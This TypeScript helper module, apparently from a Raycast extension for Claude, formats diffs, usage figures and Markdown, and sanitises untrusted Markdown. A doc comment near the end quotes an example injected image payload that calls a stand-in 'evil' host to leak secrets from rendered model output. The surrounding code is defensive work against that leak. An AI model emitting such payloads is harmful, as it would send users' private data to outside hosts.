import type { UsageInfo } from "./claude";

/** Word-level diff rendered as Markdown: removed words struck through, added words in bold. */
export function markdownDiff(before: string, after: string): string {
  const a = before.split(/(\s+)/);
  const b = after.split(/(\s+)/);
  // Guard against quadratic blow-up on very long texts.
  if (a.length * b.length > 4_000_000) return after;
  const dp: Uint32Array[] = Array.from({ length: a.length + 1 }, () => new Uint32Array(b.length + 1));
  for (let i = a.length - 1; i >= 0; i--) {
    for (let j = b.length - 1; j >= 0; j--) {
      dp[i][j] = a[i] === b[j] ? dp[i + 1][j + 1] + 1 : Math.max(dp[i + 1][j], dp[i][j + 1]);
    }
  }
  const out: string[] = [];
  let i = 0;
  let j = 0;
  const removed: string[] = [];
  const added: string[] = [];
  const flush = () => {
    const r = removed.join("").trim();
    const ad = added.join("").trim();
    if (r) out.push(`~~${r}~~`);
    if (r && ad) out.push(" ");
    if (ad) out.push(`**${ad}**`);
    if (r || ad) {
      const tail = (added.length ? added : removed).join("").match(/\s+$/)?.[0];
      if (tail) out.push(tail);
    }
    removed.length = 0;
    added.length = 0;
  };
  while (i < a.length && j < b.length) {
    if (a[i] === b[j]) {
      flush();
      out.push(a[i]);
      i++;
      j++;
    } else if (dp[i + 1][j] >= dp[i][j + 1]) {
      removed.push(a[i++]);
    } else {
      added.push(b[j++]);
    }
  }
  while (i < a.length) removed.push(a[i++]);
  while (j < b.length) added.push(b[j++]);
  flush();
  return out.join("");
}

export function firstCodeBlock(markdown: string): string | undefined {
  const m = /```[^\n]*\n([\s\S]*?)```/.exec(markdown);
  return m?.[1].replace(/\n$/, "");
}

export function seconds(ms?: number): string {
  if (ms === undefined) return "";
  return ms < 10_000 ? `${(ms / 1000).toFixed(1)} s` : `${Math.round(ms / 1000)} s`;
}

function resetIn(epochSeconds: number): string {
  const mins = Math.max(0, Math.round((epochSeconds * 1000 - Date.now()) / 60_000));
  if (mins < 60) return `${mins} min`;
  const h = Math.floor(mins / 60);
  if (h < 48) return `${h} h ${mins % 60} min`;
  return `${Math.round(h / 24)} days`;
}

export function usageLine(u?: UsageInfo): string | undefined {
  if (!u) return undefined;
  const parts: string[] = [];
  if (u.fiveHour)
    parts.push(`5-hour ${Math.round(u.fiveHour.utilization * 100)}% (resets in ${resetIn(u.fiveHour.resetsAt)})`);
  if (u.sevenDay) parts.push(`weekly ${Math.round(u.sevenDay.utilization * 100)}%`);
  return parts.length ? parts.join(" · ") : undefined;
}

/** Quote text as a Markdown blockquote, trimmed for display. */
export function quote(text: string, max = 400): string {
  const t = text.trim();
  const short = t.length > max ? `${t.slice(0, max)}…` : t;
  return short
    .split("\n")
    .map((l) => `> ${l}`)
    .join("\n");
}

/** Escape Markdown so user text renders literally in a title-like line. */
export function escapeMd(text: string): string {
  return text.replace(/([\\`*_{}[\]()#+!|>~-])/g, "\\$1");
}

/**
 * Neutralise remote images before rendering untrusted Markdown (model output, selected text).
 * Raycast loads remote images on render, so an injected `![](https://evil/?q=secret)` would leak data.
 * Local file:/data: images (our own screenshots) are kept; anything else becomes a plain link.
 */
export function safeMarkdown(md: string): string {
  return md
    .replace(/!\[([^\]]*)\]\(\s*<?([^)\s>]*)>?[^)]*\)/g, (whole, alt: string, url: string) =>
      /^(file|data):/i.test(url) ? whole : `[${alt || "image"}](${url})`,
    )
    .replace(/!\[([^\]]*)\]\[([^\]]*)\]/g, "[$1][$2]")
    .replace(/<img\b/gi, "&lt;img");
}
